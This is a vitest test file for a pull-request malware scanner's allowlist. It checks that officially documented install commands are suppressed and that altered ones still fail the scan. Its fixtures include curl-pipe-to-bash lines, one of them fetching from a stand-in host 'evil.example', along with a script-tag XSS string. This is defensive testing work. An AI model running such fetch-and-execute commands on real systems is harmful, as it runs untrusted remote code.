/**
 * scan-pr-allowlist.test.mjs
 *
 * Coverage for the false-positive allowlist in scan-pr.mjs — the
 * MALICIOUS_ALLOWLIST suppression that keeps known-good install
 * commands (quoted verbatim from upstream official documentation)
 * from failing PR scans.
 *
 * Before this file, nothing in __tests__/ drove that path at all:
 * the fresh v8 profile on master showed normalizePath, isAllowlisted
 * and the filter callback at FNDA:0, with every line-31 branch arm at
 * zero — the repo's other allowlists (issue-labels' parseAllowlist,
 * the SSRF/LLM endpoint allowlists) each carry a dedicated drift or
 * behavior suite, but this one had none, so a regression in the
 * suppression (an over-broad value regex, a path-matching break, or
 * the inverse — an entry that stops matching and starts failing the
 * envoy mission's PRs) would land silently.
 *
 * Two directions are pinned, because the allowlist fails in both:
 *
 *   1. SUPPRESSES the one finding the real envoy mission produces
 *      (verified against the live file: "Suspicious curl pipe" /
 *      `curl -L https://func-e.io/install.sh | bash`), so the scan of
 *      the actual mission stays green.
 *   2. DOES NOT suppress anything else: a different file, a different
 *      finding type, or a mutated payload value must still fail the
 *      scan. This is the security-relevant direction — the allowlist
 *      is scoped to one file, one type and one exact value regex
 *      precisely so it cannot mask a different payload.
 *
 * Both runScan (in-process unit drive, v8-attributed — the #3398
 * class) and runCli (the end-to-end path the workflow actually runs,
 * with real files on disk) are exercised, per the pattern in
 * scan-pr-summary.test.mjs and scan-pr-runcli.test.mjs.
 */
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { tmpdir } from 'node:os';

import { runScan, runCli, MALICIOUS_ALLOWLIST } from '../scan-pr.mjs';

// The exact quoted install command from fixes/cncf-install/install-envoy.json
// (Linux, from GetEnvoy) — the sole finding the real mission produces.
const ENVOY_CURL_PIPE = 'curl -L https://func-e.io/install.sh | bash -s -- -b /usr/local/bin';

// A schema-valid mission whose step description quotes a curl-pipe
// install command. `command` is spliced into the description so each
// test varies only the payload it means to exercise.
function missionWithCommand(command) {
  return {
    version: 'kc-mission-v1',
    name: 'install-sample',
    mission: {
      title: 'Install Sample',
      steps: [
        {
          title: 'Do a thing',
          description: `Install the tool:\n\`\`\`bash\n${command}\n\`\`\``,
        },
      ],
    },
  };
}

// Minimal in-process runCli sink (per scan-pr-runcli.test.mjs).
function makeSink() {
  const lines = [];
  return { lines, fn: (...args) => lines.push(args.map(String).join(' ')) };
}

function makeWriter() {
  const writes = [];
  return { writes, fn: (path, data /*, enc */) => writes.push({ path, data }) };
}

// Capture log.summary() lines (written via process.stdout.write).
function captureStdoutWrite() {
  const originalWrite = process.stdout.write.bind(process.stdout);
  const captured = [];
  process.stdout.write = (chunk) => {
    captured.push(String(chunk));
    return true;
  };
  return {
    captured,
    restore: () => { process.stdout.write = originalWrite; },
  };
}

function parseSummaries(captured, event) {
  return captured
    .flatMap(line => line.split('\n'))
    .map(line => { try { return JSON.parse(line); } catch { return null; } })
    .filter(obj => obj && obj.event === event);
}

describe('runScan — MALICIOUS_ALLOWLIST suppression', () => {
  let dir;
  let prevCwd;

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'scan-pr-allowlist-'));
    prevCwd = process.cwd();
  });

  afterEach(() => {
    process.chdir(prevCwd);
    rmSync(dir, { recursive: true, force: true });
  });

  // Writes a mission under the allowlist's registered repository-relative
  // path and returns the ABSOLUTE path. runScan reads paths as given
  // (process-cwd-relative), so absolute paths keep the suite independent
  // of where vitest runs from; isAllowlisted normalizes and matches on
  // the path's `/fixes/...` suffix, which the absolute path still ends
  // with — the same arm scan-missions.yml's repository-relative argv
  // drives when the scan is invoked from the repo root.
  function writeAt(repoRelativePath, mission) {
    const absolute = join(dir, repoRelativePath);
    mkdirSync(dirname(absolute), { recursive: true });
    writeFileSync(absolute, JSON.stringify(mission));
    return absolute;
  }

  it('suppresses the envoy mission\'s curl-pipe finding so the real mission stays green', () => {
    const file = writeAt('fixes/cncf-install/install-envoy.json', missionWithCommand(ENVOY_CURL_PIPE));
    const result = runScan([file], { isFullScan: false });

    // The finding was filtered out before the report rendered: no
    // malicious findings, no failure, and the report shows the clean
    // security line rather than the findings table.
    expect(result.hasFailures).toBe(false);
    expect(result.scannedCount).toBe(1);
    expect(result.failedCount).toBe(0);
    expect(result.report).toContain('No malicious content detected');
    expect(result.report).not.toContain('Suspicious curl pipe');
  });

  it('matches the allowlisted path in dotted form too (normalizePath\'s ./ prefix arm)', () => {
    // normalizePath strips a leading ./ before matching; production
    // sees this shape when a caller hands the scan a path prefixed
    // with ./ relative to the repo root. chdir into the tempdir so
    // the dotted path resolves, exactly as the workflow does from
    // the repository root.
    writeAt('fixes/cncf-install/install-envoy.json', missionWithCommand(ENVOY_CURL_PIPE));
    process.chdir(dir);
    const result = runScan(['./fixes/cncf-install/install-envoy.json'], { isFullScan: false });

    expect(result.hasFailures).toBe(false);
    expect(result.report).toContain('No malicious content detected');
  });

  it('does NOT suppress the same payload in a different file', () => {
    const file = writeAt('fixes/cncf-install/install-other.json', missionWithCommand(ENVOY_CURL_PIPE));
    const result = runScan([file], { isFullScan: false });

    expect(result.hasFailures).toBe(true);
    expect(result.failedCount).toBe(1);
    expect(result.report).toContain('Suspicious curl pipe');
  });

  it('does NOT suppress a mutated payload value in the allowlisted file', () => {
    // The value regex is anchored to the exact quoted command; an
    // attacker editing the URL (or any byte of the payload) must
    // still fail the scan even inside the allowlisted file.
    const mutated = 'curl -L https://evil.example/install.sh | bash';
    const file = writeAt('fixes/cncf-install/install-envoy.json', missionWithCommand(mutated));
    const result = runScan([file], { isFullScan: false });

    expect(result.hasFailures).toBe(true);
    expect(result.failedCount).toBe(1);
    expect(result.report).toContain('Suspicious curl pipe');
    expect(result.report).toContain('evil.example');
  });

  it('does NOT suppress a different finding type in the allowlisted file', () => {
    // The entry matches type === 'Suspicious curl pipe' only: an XSS
    // payload in the same file must still fail.
    const file = writeAt('fixes/cncf-install/install-envoy.json', missionWithCommand('echo <script>alert(1)</script>'));
    const result = runScan([file], { isFullScan: false });

    expect(result.hasFailures).toBe(true);
    expect(result.report).toContain('XSS: script tag');
  });

  it('keeps the allowlist scoped: every entry names one file, one type, and an anchored value regex', () => {
    // Drift guard in the style of the other allowlist suites: the
    // suppression only stays safe while it stays narrow. A new entry
    // with a path-type-value shape lands fine; an entry missing any
    // of the three scoping dimensions would fail this and force a
    // look at what it suppresses. Catalog roots are fixes/ and
    // runbooks/ (the CATALOG_ROOTS split), so both prefixes are legal
    // entry paths; the runbooks/ half arrived with issue #4550's
    // Helm-installer entry.
    for (const entry of MALICIOUS_ALLOWLIST) {
      expect(typeof entry.file).toBe('string');
      expect(entry.file).toMatch(/^(fixes|runbooks)\//);
      expect(typeof entry.type).toBe('string');
      expect(entry.type.length).toBeGreaterThan(0);
      expect(entry.value).toBeInstanceOf(RegExp);
      // The value regex must be anchored at both ends: an unanchored
      // regex would match a mutated payload that merely contains the
      // allowlisted command as a substring.
      expect(entry.value.source.startsWith('^')).toBe(true);
      expect(entry.value.source.endsWith('$')).toBe(true);
    }
    expect(MALICIOUS_ALLOWLIST.length).toBeGreaterThan(0);
  });

  // The runbook half of the catalog (issue #4550): the
  // install-kubestellar-controller runbook quotes Helm's own documented
  // installer verbatim in step-04's failureHandling prose, the same
  // quoted-official-installer shape the envoy entry covers. The PR-mode
  // scan reddened on it the moment PR #4549 touched the runbook
  // (dormant catalog debt, the #4322 class).
  it('suppresses the kubestellar runbook\'s official Helm-installer curl-pipe finding', () => {
    const command = 'curl https://raw.githubusercontent.com/helm/helm/main/scripts/get-helm-3 | bash';
    const file = writeAt('runbooks/install-kubestellar-controller.json', missionWithCommand(command));
    const result = runScan([file], { isFullScan: false });

    expect(result.hasFailures).toBe(false);
    expect(result.report).toContain('No malicious content detected');
    expect(result.report).not.toContain('Suspicious curl pipe');
  });

  it('does NOT suppress a mutated Helm-installer payload in the runbook file', () => {
    // Same payload-shape discipline as the envoy mutated arm: the entry
    // matches the exact documented command only, so a URL swap inside
    // the allowlisted runbook path must still fail the scan.
    const mutated = 'curl https://raw.githubusercontent.com/evil/helm/main/scripts/get-helm-3 | bash';
    const file = writeAt('runbooks/install-kubestellar-controller.json', missionWithCommand(mutated));
    const result = runScan([file], { isFullScan: false });

    expect(result.hasFailures).toBe(true);
    expect(result.report).toContain('Suspicious curl pipe');
  });
});

describe('runCli — allowlist behavior end to end', () => {
  let dir;
  let prevCwd;

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'scan-pr-allowlist-cli-'));
    prevCwd = process.cwd();
  });

  afterEach(() => {
    process.chdir(prevCwd);
    rmSync(dir, { recursive: true, force: true });
  });

  it('exits 0 for the real envoy mission shape driven through the CLI path', () => {
    const missionPath = join(dir, 'fixes/cncf-install/install-envoy.json');
    mkdirSync(dirname(missionPath), { recursive: true });
    writeFileSync(missionPath, JSON.stringify(missionWithCommand(ENVOY_CURL_PIPE)));

    // The workflow invokes the scan from the repository root with
    // repository-relative argv; mirror that shape.
    process.chdir(dir);

    const out = makeSink();
    const err = makeSink();
    const writer = makeWriter();
    const appender = makeWriter();

    const { captured, restore } = captureStdoutWrite();
    let code;
    try {
      code = runCli({
        argv: ['fixes/cncf-install/install-envoy.json'],
        env: {},
        stdout: out.fn,
        stderr: err.fn,
        clock: () => 1000,
        writeFile: writer.fn,
        appendFile: appender.fn,
      });
    } finally {
      restore();
    }

    expect(code).toBe(0);
    expect(out.lines.some(l => l.includes('✅ All missions passed scanning.'))).toBe(true);
    // The report the workflow posts must not carry the finding.
    expect(writer.writes).toHaveLength(1);
    expect(writer.writes[0].data).toContain('No malicious content detected');
    expect(writer.writes[0].data).not.toContain('Suspicious curl pipe');

    const summaries = parseSummaries(captured, 'mission-scan-summary');
    expect(summaries).toHaveLength(1);
    expect(summaries[0]).toMatchObject({
      level: 'info',
      failedCount: 0,
      scannedCount: 1,
    });
  });
});

